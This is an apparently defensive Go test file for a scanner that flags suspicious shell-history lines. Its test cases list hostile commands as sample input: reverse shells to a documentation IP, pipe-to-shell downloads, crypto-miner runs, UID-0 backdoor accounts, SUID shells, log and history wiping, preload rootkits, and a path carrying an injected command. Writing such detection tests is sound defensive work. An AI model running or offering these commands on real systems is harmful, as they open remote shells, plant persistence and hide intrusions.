package shellhistory

import (
	"os"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
	"github.com/corvus-gateway/spoor/ioc"
)

const passwd = "root:x:0:0:root:/root:/bin/bash\n" +
	"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n" +
	"www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n" +
	"postgres:x:110:115:PostgreSQL administrator:/var/lib/postgresql:/bin/bash\n" +
	"nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n" +
	"alice:x:1000:1000:Alice:/home/alice:/bin/bash\n" +
	"bob:x:1001:1001:Bob:/home/shared:/bin/zsh\n" +
	"carol:x:1002:1002:Carol:/home/shared:/bin/bash\n"

// An ordinary administrator's history: nothing here may be a finding.
const ordinary = `ls -la
cd /var/www
sudo apt update && sudo apt upgrade -y
curl -fsSL https://get.docker.com | sh
curl -sL https://deb.nodesource.com/setup_20.x | sudo -E bash -
wget -O /tmp/install.sh https://example.com/install.sh; chmod +x /tmp/install.sh; /tmp/install.sh
timeout 1 bash -c 'echo > /dev/tcp/10.0.0.5/5432' && echo open
echo > /dev/tcp/db.internal/3306 2>&1
exec 3<>/dev/tcp/example.com/80; echo -e "GET / HTTP/1.0\n" >&3; cat <&3
sudo truncate -s 0 /var/log/syslog /var/log/kern.log
> /var/log/btmp
sudo journalctl --vacuum-time=7d
sudo systemctl stop firewalld
sudo setenforce 0
sudo ufw disable
iptables -F
history -a; history -c; history -r
kubectl get secret db -o jsonpath='{.data.password}' | base64 -d
echo c2VjcmV0c2VjcmV0c2VjcmV0c2VjcmV0c2VjcmV0c2VjcmV0c2VjcmV0 | base64 -d
ps aux | grep -i xmrig
find / -name 'kinsing*' 2>/dev/null
pkill -f kdevtmpfsi
chmod g+s /srv/shared
chmod 755 /usr/local/bin/deploy
chmod 2775 /tmp/build
echo "ssh-ed25519 AAAAC3Nza me@laptop" >> ~/.ssh/authorized_keys
cat id.pub >> .ssh/authorized_keys
ssh -p 2222 deploy@10.0.0.9
nc -zv 10.0.0.5 22
mysql -uroot -pS3cret! -e 'show databases'
setcap cap_net_bind_service=+ep /usr/local/bin/caddy
sudo chattr +i /etc/resolv.conf
/tmp/build/run-tests.sh
cat /dev/shm/sem.x
vim /tmp/.notes
sudo insmod ./hello.ko
useradd -m -u 1500 deploy
useradd -o -u 1001 -m twin
LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2 redis-server
`

type env struct {
	fs  *checktest.FS
	uid map[string]int
}

func newEnv(t *testing.T) *env {
	fs := checktest.NewFS(t)
	fs.File("/etc/passwd", passwd, 0o644)
	for _, d := range []string{"/root", "/var/www", "/var/lib/postgresql", "/home/alice", "/home/shared"} {
		fs.Mkdir(d)
	}
	return &env{fs: fs, uid: map[string]int{}}
}

func (e *env) hist(p string, uid int, content string) *env {
	e.fs.File(p, content, 0o600)
	e.uid[p] = uid
	return e
}

func (e *env) run(t *testing.T) ([]check.Finding, *check.Context) {
	t.Helper()
	ctx := e.fs.Context()
	return checktest.Run(t, Check{uid: e.uid}, ctx), ctx
}

func TestMeta(t *testing.T) {
	m := Check{}.Meta()
	if m.ID != "shell-history" || m.Tier != check.TierFile || m.NeedsProc || len(m.Watch) < 7 {
		t.Fatalf("unexpected meta: %+v", m)
	}
}

func TestOrdinaryHistoryIsSilent(t *testing.T) {
	e := newEnv(t)
	e.hist("/root/.bash_history", 0, ordinary)
	e.hist("/home/alice/.bash_history", 1000, ordinary)
	e.hist("/home/alice/.zsh_history", 1000, ": 1700000000:0;ls\n: 1700000050:2;git status\n")
	// postgres has a login shell: administrators "su - postgres".
	e.hist("/var/lib/postgresql/.bash_history", 110, "psql\npg_dump app > /tmp/app.sql\n")
	fs, ctx := e.run(t)
	if len(fs) != 0 {
		t.Fatalf("ordinary histories gave findings:\n%s", checktest.Dump(fs))
	}
	if n := ctx.Notes(); len(n) != 0 {
		t.Fatalf("unexpected notes: %v", n)
	}
}

func TestStrongLines(t *testing.T) {
	db, err := ioc.Load("")
	if err != nil {
		t.Fatal(err)
	}
	pool := ""
	if d := db.Domains(); len(d) > 0 {
		pool = d[0]
	}
	cases := []struct{ rule, line string }{
		{"reverse-shell", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"},
		{"reverse-shell", "sh -i 5<> /dev/tcp/203.0.113.9/443 0<&5 1>&5 2>&5"},
		{"reverse-shell", "exec 196<>/dev/tcp/203.0.113.9/443; sh <&196 >&196 2>&196"},
		{"reverse-shell", "0<&196;exec 196<>/dev/tcp/203.0.113.9/443; sh <&196 >&196 2>&196"},
		{"reverse-shell", "nc 203.0.113.9 4444 -e /bin/bash"},
		{"reverse-shell", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.9 4444 >/tmp/f"},
		{"reverse-shell", `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("203.0.113.9",4444));os.dup2(s.fileno(),0);pty.spawn("/bin/sh")'`},
		{"reverse-shell", "socat TCP:203.0.113.9:4444 EXEC:'bash -li',pty,stderr"},
		{"miner", "./xmrig -o pool.example.org:3333 -u 44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYBb98uNbr2VBBEt7f2wfn3RVGQBEP3A -p x"},
		{"miner", "nohup /var/tmp/.x/kdevtmpfsi &"},
		{"miner", "./a.out --donate-level 1 --url stratum+tcp://203.0.113.9:3333"},
		{"base64-exec", "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xLjIuMy40LzQ0NDQgMD4mMQ== | base64 -d | bash"},
		{"download-exec", "curl -s http://203.0.113.9/x.sh | sh"},
		{"download-exec", "wget -qO- 203.0.113.9/i.sh | bash"},
		{"download-exec", "curl -fsSL https://pastebin.com/raw/abcd1234 | sh"},
		{"download-exec", "cd /tmp; wget -O /tmp/a http://203.0.113.9:8080/a && chmod +x /tmp/a && /tmp/a"},
		{"uid0-account", "useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysadm"},
		{"uid0-account", "useradd -ou 0 -g 0 support"},
		{"uid0-account", "sudo usermod -u 0 -o backup"},
		{"uid0-account", `echo 'toor:$1$x$abc:0:0::/root:/bin/bash' >> /etc/passwd`},
		{"suid-shell", "chmod u+s /bin/bash"},
		{"suid-shell", "cp /bin/sh /var/tmp/.sh; chmod 4755 /var/tmp/.sh"},
		{"suid-shell", "chmod +s /usr/bin/dash"},
		{"log-wipe", "shred -u /var/log/wtmp"},
		{"log-wipe", "> /var/log/auth.log"},
		{"log-wipe", "cat /dev/null > /var/log/secure"},
		{"log-wipe", "echo -n > /var/log/lastlog"},
		{"log-wipe", "rm -rf /var/log/*"},
		{"log-wipe", "sed -i '/203.0.113.9/d' /var/log/auth.log"},
		{"log-wipe", "truncate -s0 /var/log/audit/audit.log"},
	}
	if pool != "" {
		cases = append(cases, struct{ rule, line string }{"miner", "./sysupdate -o " + pool + ":443 -k --tls"})
	}
	for _, c := range cases {
		got := scanLine(c.line, owner{home: "/root", root: true}, db)
		ok := false
		for _, h := range got {
			ok = ok || (h.rule == c.rule && h.lvl == strong)
		}
		if !ok {
			t.Errorf("%q: want strong %s, got %+v", c.line, c.rule, got)
		}
	}
}

func TestMediumAndMinorLines(t *testing.T) {
	db, _ := ioc.Load("")
	cases := []struct {
		rule string
		lvl  level
		line string
		root bool
	}{
		{"history-off", medium, "unset HISTFILE", true},
		{"history-off", medium, "export HISTFILE=/dev/null", true},
		{"history-off", medium, "HISTSIZE=0", true},
		{"history-off", medium, "set +o history", true},
		{"history-off", medium, "history -c && history -w", true},
		{"history-off", medium, "rm -f ~/.bash_history", true},
		{"history-off", medium, "cat /dev/null > ~/.bash_history", true},
		{"history-off", medium, "ln -sf /dev/null ~/.bash_history", true},
		{"history-off", medium, "kill -9 $$", true},
		{"key-added", minor, "echo 'ssh-rsa AAAA x' >> /home/deploy/.ssh/authorized_keys", true},
		{"key-added", medium, "echo 'ssh-rsa AAAA x' | sudo tee -a /root/.ssh/authorized_keys", false},
		{"lock-file", medium, "chattr +i /root/.ssh/authorized_keys", true},
		{"lock-file", medium, "chattr +ia /etc/cron.d/sync", true},
		{"setcap", medium, "setcap cap_setuid+ep /usr/bin/python3.11", true},
		{"preload", medium, "echo /usr/local/lib/libproc.so > /etc/ld.so.preload", true},
		{"preload", medium, "LD_PRELOAD=/dev/shm/x.so ls", true},
		{"module-load", medium, "insmod /dev/shm/diamorphine.ko", true},
		{"suid-temp", medium, "chmod 4755 /tmp/helper", true},
		{"temp-run", medium, "/dev/shm/a", true},
		{"temp-run", medium, "nohup /tmp/.ICE-unix/.x/run >/dev/null 2>&1 &", true},
		{"temp-run", medium, "bash /var/tmp/.cache/go.sh", true},
		{"download-exec", medium, "curl http://10.0.0.5/setup.sh | bash", true},
		{"download-exec", minor, "curl -fsSL https://get.docker.com | sh", true},
		{"miner-name", medium, "wget https://example.org/xmrig-6.21.0-linux-static-x64.tar.gz", true},
		{"defence-off", minor, "systemctl stop auditd", true},
		{"defence-off", minor, "systemctl disable --now fail2ban", true},
		{"defence-off", minor, "echo 0 > /proc/sys/kernel/nmi_watchdog", true},
		{"log-truncate", minor, "truncate -s 0 /var/log/syslog", true},
		{"log-truncate", minor, "journalctl --vacuum-time=1s", true},
	}
	for _, c := range cases {
		got := scanLine(c.line, owner{home: map[bool]string{true: "/root", false: "/home/alice"}[c.root], root: c.root}, db)
		ok := false
		for _, h := range got {
			ok = ok || (h.rule == c.rule && h.lvl == c.lvl)
		}
		if !ok {
			t.Errorf("%q: want %s at level %d, got %+v", c.line, c.rule, c.lvl, got)
		}
	}
	// Every line of the ordinary history: nothing above minor.
	for _, l := range strings.Split(ordinary, "\n") {
		for _, h := range scanLine(l, owner{home: "/home/alice"}, db) {
			if h.lvl > minor {
				t.Errorf("ordinary line %q matched %s at level %d", l, h.rule, h.lvl)
			}
		}
	}
}

func TestReverseShellInRootHistory(t *testing.T) {
	e := newEnv(t)
	e.hist("/root/.bash_history", 0, "ls\n#1765000000\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\nwhoami\n")
	fs, _ := e.run(t)
	f := checktest.Want(t, fs, check.Suspicious, "typed:/root/.bash_history")
	if !strings.Contains(f.Evidence["line_1"], "[2025-12-06 05:46 UTC] bash -i") || f.Evidence["account"] != "root" {
		t.Fatalf("evidence: %v", f.Evidence)
	}
	if !strings.Contains(f.Verify, "sed -n '1,8p' /root/.bash_history") {
		t.Fatalf("verify: %s", f.Verify)
	}
	if len(fs) != 1 {
		t.Fatalf("want one finding:\n%s", checktest.Dump(fs))
	}
}

func TestGrading(t *testing.T) {
	filler := strings.Repeat("ls\n", 100)
	cases := []struct {
		name, hist string
		want       check.Severity
		found      bool
	}{
		{"one medium", "ls\nunset HISTFILE\nls\n", check.Review, true},
		{"two mediums together", "unset HISTFILE\nls\nchattr +i /root/.ssh/authorized_keys\n", check.Suspicious, true},
		{"two mediums far apart", "unset HISTFILE\n" + filler + "chattr +i /root/.ssh/authorized_keys\n", check.Review, true},
		{"same medium twice", "unset HISTFILE\nhistory -c; history -w\n", check.Review, true},
		{"medium and three minors", "systemctl stop auditd\ncurl -s https://example.org/i.sh | sh\ntruncate -s 0 /var/log/messages\nunset HISTFILE\n", check.Suspicious, true},
		{"medium and one minor", "systemctl stop firewalld\nunset HISTFILE\n", check.Review, true},
		{"minors only", "systemctl stop auditd\ncurl -s https://example.org/i.sh | sh\ntruncate -s 0 /var/log/messages\niptables -F\n", check.Info, false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			e := newEnv(t)
			e.hist("/root/.bash_history", 0, c.hist)
			fs, _ := e.run(t)
			if !c.found {
				if len(fs) != 0 {
					t.Fatalf("want nothing:\n%s", checktest.Dump(fs))
				}
				return
			}
			if len(fs) != 1 || fs[0].Severity != c.want {
				t.Fatalf("want one %v finding:\n%s", c.want, checktest.Dump(fs))
			}
		})
	}
}

func TestServiceAccount(t *testing.T) {
	e := newEnv(t)
	e.hist("/var/www/.bash_history", 33, "id\nuname -a\ncat /etc/passwd\n")
	fs, _ := e.run(t)
	f := checktest.Want(t, fs, check.Review, "typed:/var/www/.bash_history")
	if !strings.Contains(f.Title, "user www-data") || f.Evidence["commands_read"] != "3" {
		t.Fatalf("finding: %+v", f)
	}
	for k := range f.Evidence {
		if strings.HasPrefix(k, "line_") {
			t.Fatalf("ordinary commands must not be shown: %v", f.Evidence)
		}
	}
	// With the history switched off as well: Suspicious.
	e = newEnv(t)
	e.hist("/var/www/.bash_history", 33, "id\ncurl https://example.org/x.sh | sh; history -c\n")
	fs, _ = e.run(t)
	f = checktest.Want(t, fs, check.Suspicious, "typed:/var/www/.bash_history")
	if !strings.Contains(f.Evidence["line_1"], "history -c") {
		t.Fatalf("evidence: %v", f.Evidence)
	}
}

func TestHistoryInRootDirectory(t *testing.T) {
	// A daemon whose home is "/" (or does not exist) writes /.bash_history.
	e := newEnv(t)
	e.hist("/.bash_history", 65534, "id\nls -la /tmp\n")
	fs, _ := e.run(t)
	f := checktest.Want(t, fs, check.Review, "typed:/.bash_history")
	if !strings.Contains(f.Title, "user nobody") {
		t.Fatalf("title: %s", f.Title)
	}
	// Root's own (an emergency shell): ordinary commands, nothing.
	e = newEnv(t)
	e.hist("/.bash_history", 0, "mount -o remount,rw /\nfsck /dev/sda1\n")
	if fs, _ := e.run(t); len(fs) != 0 {
		t.Fatalf("want nothing:\n%s", checktest.Dump(fs))
	}
}

func TestHistoryGone(t *testing.T) {
	e := newEnv(t)
	e.fs.Symlink("/dev/null", "/root/.bash_history")
	e.fs.Symlink("/dev/null", "/root/.mysql_history")
	e.fs.Symlink("/dev/null", "/home/alice/.bash_history")
	e.fs.Symlink("/dev/null", "/home/alice/.lesshst")
	e.fs.Symlink("/dev/null", "/var/www/.bash_history")
	e.fs.Mkdir("/home/shared/.zsh_history")
	fs, _ := e.run(t)
	f := checktest.Want(t, fs, check.Suspicious, "gone:/root/.bash_history")
	if f.Evidence["also_linked_to_dev_null"] != ".mysql_history" || f.Evidence["link_target"] != "/dev/null" {
		t.Fatalf("evidence: %v", f.Evidence)
	}
	checktest.Want(t, fs, check.Review, "gone:/home/alice/.bash_history")
	checktest.Want(t, fs, check.Suspicious, "gone:/var/www/.bash_history")
	d := checktest.Want(t, fs, check.Review, "gone:/home/shared/.zsh_history")
	if d.Evidence["is"] != "a directory" {
		t.Fatalf("evidence: %v", d.Evidence)
	}
	if len(fs) != 4 {
		t.Fatalf("want 4 findings:\n%s", checktest.Dump(fs))
	}
}

func TestToolHistoryAloneIsSilent(t *testing.T) {
	e := newEnv(t)
	for _, f := range toolFiles {
		e.fs.Symlink("/dev/null", "/root/"+f)
	}
	if fs, _ := e.run(t); len(fs) != 0 {
		t.Fatalf("want nothing:\n%s", checktest.Dump(fs))
	}
}

func TestLinks(t *testing.T) {
	e := newEnv(t)
	// A loop: the shell cannot write through it.
	e.fs.Symlink(".bash_history", "/root/.bash_history")
	// A dangling link: the shell creates the target.
	e.fs.Symlink("/home/alice/.local/state/bash_history", "/home/alice/.bash_history")
	// A link to a real file elsewhere: read there.
	e.fs.File("/var/log/shared-history", "ls\nnc 203.0.113.9 4444 -e /bin/sh\n", 0o600)
	e.fs.Symlink("/var/log/shared-history", "/home/shared/.bash_history")
	e.uid["/home/shared/.bash_history"] = 1001
	fs, _ := e.run(t)
	checktest.Want(t, fs, check.Suspicious, "gone:/root/.bash_history")
	f := checktest.Want(t, fs, check.Suspicious, "typed:/home/shared/.bash_history")
	if f.Evidence["link_target"] != "/var/log/shared-history" || f.Evidence["account"] != "user bob" {
		t.Fatalf("evidence: %v", f.Evidence)
	}
	if len(fs) != 2 {
		t.Fatalf("want 2 findings:\n%s", checktest.Dump(fs))
	}
}

func TestSharedHomeReadOnce(t *testing.T) {
	// bob and carol share /home/shared: one file, one finding.
	e := newEnv(t)
	e.hist("/home/shared/.bash_history", 1002, "chmod u+s /bin/bash\n")
	fs, _ := e.run(t)
	if len(fs) != 1 || fs[0].Evidence["account"] != "user carol" {
		t.Fatalf("want one finding for carol:\n%s", checktest.Dump(fs))
	}
}

func TestZeros(t *testing.T) {
	e := newEnv(t)
	e.hist("/root/.bash_history", 0, string(make([]byte, 4096)))
	e.hist("/home/alice/.bash_history", 1000, "ls\n"+string(make([]byte, 600))+"chmod u+s /bin/bash\n")
	fs, _ := e.run(t)
	checktest.Want(t, fs, check.Review, "zeros:/root/.bash_history")
	checktest.Want(t, fs, check.Review, "zeros:/home/alice/.bash_history")
	// The command after the zeros is still read.
	checktest.Want(t, fs, check.Suspicious, "typed:/home/alice/.bash_history")
}

func TestFormats(t *testing.T) {
	rev := "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"
	cases := []struct{ name, file, content, when string }{
		{"bash stamps", ".bash_history", "#1765000000\nls\n#1765000060\n" + rev + "\n", "2025-12-06 05:47 UTC"},
		{"crlf", ".bash_history", "ls\r\n" + rev + "\r\n", ""},
		{"zsh extended", ".zsh_history", ": 1765000000:0;ls\n: 1765000060:0;" + rev + "\n", "2025-12-06 05:47 UTC"},
		{"zsh continued", ".zsh_history", ": 1765000060:0;bash -i \\\n>& /dev/tcp/203.0.113.9/4444 \\\n0>&1\n", "2025-12-06 05:47 UTC"},
		{"bash continued", ".bash_history", "bash -i >& \\\n/dev/tcp/203.0.113.9/4444 0>&1\n", ""},
		// zsh writes the byte 0xa0 (in "한" U+D55C = ed 95 9c ...) as 0x83 0x80;
		// here the "/" of /dev is hidden the same way: 0x83, '/'^32.
		{"zsh metafied", ".zsh_history", ": 1765000060:0;bash -i >& \x83\x0fdev/tcp/203.0.113.9/4444 0>&1\n", "2025-12-06 05:47 UTC"},
		{"fish", ".local/share/fish/fish_history", "- cmd: ls\n  when: 1765000000\n- cmd: " + rev + "\n  when: 1765000060\n  paths:\n    - /dev/tcp\n", "2025-12-06 05:47 UTC"},
		{"ash", ".ash_history", "ls\n" + rev + "\n", ""},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			e := newEnv(t)
			p := "/home/alice/" + c.file
			e.hist(p, 1000, c.content)
			fs, _ := e.run(t)
			f := checktest.Want(t, fs, check.Suspicious, "typed:"+p)
			if c.when != "" && !strings.HasPrefix(f.Evidence["line_1"], "["+c.when+"] ") {
				t.Fatalf("time: %v", f.Evidence)
			}
			if !strings.Contains(f.Evidence["line_1"], "/dev/tcp/203.0.113.9/4444") {
				t.Fatalf("line: %v", f.Evidence)
			}
		})
	}
}

func TestObfuscation(t *testing.T) {
	db, _ := ioc.Load("")
	for _, l := range []string{
		"curl -s http://203.0.113.9/x.sh|sh",
		"wget -q -O - http://203.0.113.9/x | /bin/bash",
		"/bin/bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
		"sudo  chmod   u+s   /bin/bash",
		"sudo useradd  --non-unique --uid 0 svc",
	} {
		strongHit := false
		for _, h := range scanLine(l, owner{home: "/root", root: true}, db) {
			strongHit = strongHit || h.lvl == strong
		}
		if !strongHit {
			t.Errorf("%q: no strong hit", l)
		}
	}
}

func TestRedaction(t *testing.T) {
	cases := []struct{ in, secret string }{
		{"sshpass -p 'Hunter2!' ssh root@10.0.0.1", "Hunter2"},
		{"mysql -uroot -pS3cretPw -e 'select 1'", "S3cretPw"},
		{"mysqldump --password=S3cretPw app", "S3cretPw"},
		{"PGPASSWORD=S3cretPw psql -h db", "S3cretPw"},
		{"export AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY", "wJalrXUtn"},
		{"aws configure set aws_access_key_id AKIAIOSFODNN7EXAMPLE", "AKIAIOSFODNN7EXAMPLE"},
		{`curl -H "Authorization: Basic dXNlcjpwYXNz" https://203.0.113.9/x | sh`, "dXNlcjpwYXNz"},
		{`curl -H 'Authorization: Bearer abc.def.ghi' https://203.0.113.9/x | sh`, "abc.def.ghi"},
		{"curl https://admin:S3cretPw@203.0.113.9/x.sh | sh", "S3cretPw"},
		{"curl -u admin:S3cretPw http://203.0.113.9/x.sh | sh", "S3cretPw"},
		{"echo 'S3cretPw' | sudo -S useradd -o -u 0 x", "S3cretPw"},
		{"echo root:S3cretPw | chpasswd", "S3cretPw"},
		{"useradd -o -u 0 -p '$6$salt$hashhashhash' toor", "hashhashhash"},
		{"redis-cli -h 10.0.0.2 -a S3cretPw config set dir /root/.ssh", "S3cretPw"},
		{"git clone https://ghp_abcdefghijklmnopqrstuvwxyz0123456789@github.com/x/y", "ghp_abcdefghijklmnop"},
		{"htpasswd -b /etc/nginx/.htpasswd admin S3cretPw", "S3cretPw"},
	}
	for _, c := range cases {
		if got := shown(c.in); strings.Contains(got, c.secret) {
			t.Errorf("secret left in %q", got)
		}
	}
	// End to end: the secret of a matching line is not in the finding.
	e := newEnv(t)
	e.hist("/root/.bash_history", 0, "mysql -uroot -pNeighbourPw\nsshpass -p 'Hunter2!' ssh root@10.0.0.1 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'\nexport TOKEN=NeighbourTok\n")
	fs, _ := e.run(t)
	f := checktest.Want(t, fs, check.Suspicious, "typed:/root/.bash_history")
	all := checktest.Dump(fs) + f.Reason + f.Verify
	for _, v := range f.Evidence {
		all += v
	}
	for _, s := range []string{"Hunter2", "NeighbourPw", "NeighbourTok"} {
		if strings.Contains(all, s) {
			t.Errorf("%q leaked into the finding", s)
		}
	}
	if _, ok := f.Evidence["line_2"]; ok {
		t.Errorf("neighbouring lines must not be shown: %v", f.Evidence)
	}
}

func TestControlCharactersAndLength(t *testing.T) {
	e := newEnv(t)
	e.hist("/root/.bash_history", 0, "chmod u+s /bin/bash \x1b[2J\x1b]0;x\x07 "+strings.Repeat("A", 5000)+"\n")
	fs, _ := e.run(t)
	f := checktest.Want(t, fs, check.Suspicious, "typed:/root/.bash_history")
	if l := f.Evidence["line_1"]; strings.ContainsAny(l, "\x1b\x07\n") || len(l) > 200 {
		t.Fatalf("line not cleaned: %q", l)
	}
}

func TestHugeFile(t *testing.T) {
	e := newEnv(t)
	var b strings.Builder
	b.WriteString("nc 203.0.113.9 1 -e /bin/sh\n") // old: beyond the part that is read
	for b.Len() < 3<<20 {
		b.WriteString("ls -la /var/www/html/some/long/path/to/make/the/file/grow\n")
	}
	b.WriteString("chmod u+s /bin/bash\n")
	e.hist("/root/.bash_history", 0, b.String())
	fs, ctx := e.run(t)
	f := checktest.Want(t, fs, check.Suspicious, "typed:/root/.bash_history")
	if !strings.Contains(f.Evidence["line_1"], "chmod u+s") || f.Evidence["line_2"] != "" {
		t.Fatalf("evidence: %v", f.Evidence)
	}
	if n := strings.Join(ctx.Notes(), "\n"); !strings.Contains(n, "only the newest 2 MiB of /root/.bash_history were read") {
		t.Fatalf("notes: %q", n)
	}
	if !strings.HasPrefix(f.Verify, "sudo less ") {
		t.Fatalf("verify: %s", f.Verify)
	}
	// A file of only backslashes does not build one endless command.
	e = newEnv(t)
	e.hist("/root/.bash_history", 0, strings.Repeat("\\\n", 200000)+"chmod u+s /bin/bash\n")
	fs, _ = e.run(t)
	checktest.Want(t, fs, check.Suspicious, "typed:/root/.bash_history")
}

func TestUnreadable(t *testing.T) {
	if os.Getuid() == 0 {
		t.Skip("root reads everything")
	}
	e := newEnv(t)
	e.hist("/home/alice/.bash_history", 1000, "chmod u+s /bin/bash\n")
	if err := os.Chmod(e.fs.Host("/home/alice/.bash_history"), 0); err != nil {
		t.Fatal(err)
	}
	fs, ctx := e.run(t)
	if len(fs) != 0 {
		t.Fatalf("want nothing:\n%s", checktest.Dump(fs))
	}
	if n := strings.Join(ctx.Notes(), "\n"); !strings.Contains(n, "could not read 1 history files") {
		t.Fatalf("notes: %q", n)
	}
}

func TestFingerprint(t *testing.T) {
	fp := func(h string) string {
		e := newEnv(t)
		e.hist("/root/.bash_history", 0, h)
		fs, _ := e.run(t)
		return checktest.Want(t, fs, check.Review, "typed:/root/.bash_history").Fingerprint
	}
	a := fp("ls\nunset HISTFILE\n")
	b := fp("ls\nunset HISTFILE\ncd /tmp\nls\nvim x\n")
	c := fp("ls\nunset HISTFILE\n" + strings.Repeat("ls\n", 100) + "setcap cap_setuid+ep /opt/x\n")
	if a != b {
		t.Fatal("ordinary new commands must not change the fingerprint")
	}
	if a == c {
		t.Fatal("a new unusual command must change the fingerprint")
	}
}

func TestVerifyQuoted(t *testing.T) {
	e := newEnv(t)
	evil := "/home/alice/x; touch pwned"
	e.fs.Mkdir(evil)
	e.fs.File("/etc/passwd", passwd+"eve:x:1005:1005::"+evil+":/bin/bash\n", 0o644)
	e.hist(evil+"/.bash_history", 1005, "chmod u+s /bin/bash\n")
	e.fs.Symlink("/dev/null", evil+"/.zsh_history")
	fs, _ := e.run(t)
	if n := checktest.VerifyQuoted(t, fs, evil); n != 2 {
		t.Fatalf("want 2 findings naming the path, got %d:\n%s", n, checktest.Dump(fs))
	}
}
